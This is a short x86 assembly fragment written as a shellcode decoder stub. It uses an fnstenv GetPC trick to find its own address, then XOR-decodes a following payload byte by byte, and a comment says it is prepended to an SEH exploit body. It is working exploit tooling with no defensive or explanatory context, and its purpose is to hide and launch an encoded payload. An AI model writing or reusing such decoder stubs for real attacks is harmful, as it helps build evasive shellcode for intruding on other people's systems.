; fnstenv GetPC + single-byte XOR decoder, prepended to seh_body.
bits 32
    fldz                        ; any x87 op: its address becomes the FPU IP
    fnstenv [esp-0x0C]          ; FPU env; the IP field lands at [esp]
    pop ebx                     ; ebx = address of fldz
    add ebx, body - $$
    mov ecx, BODY_LEN
dec_loop:
    xor byte [ebx], DEC_KEY
    inc ebx
    loop dec_loop
body:
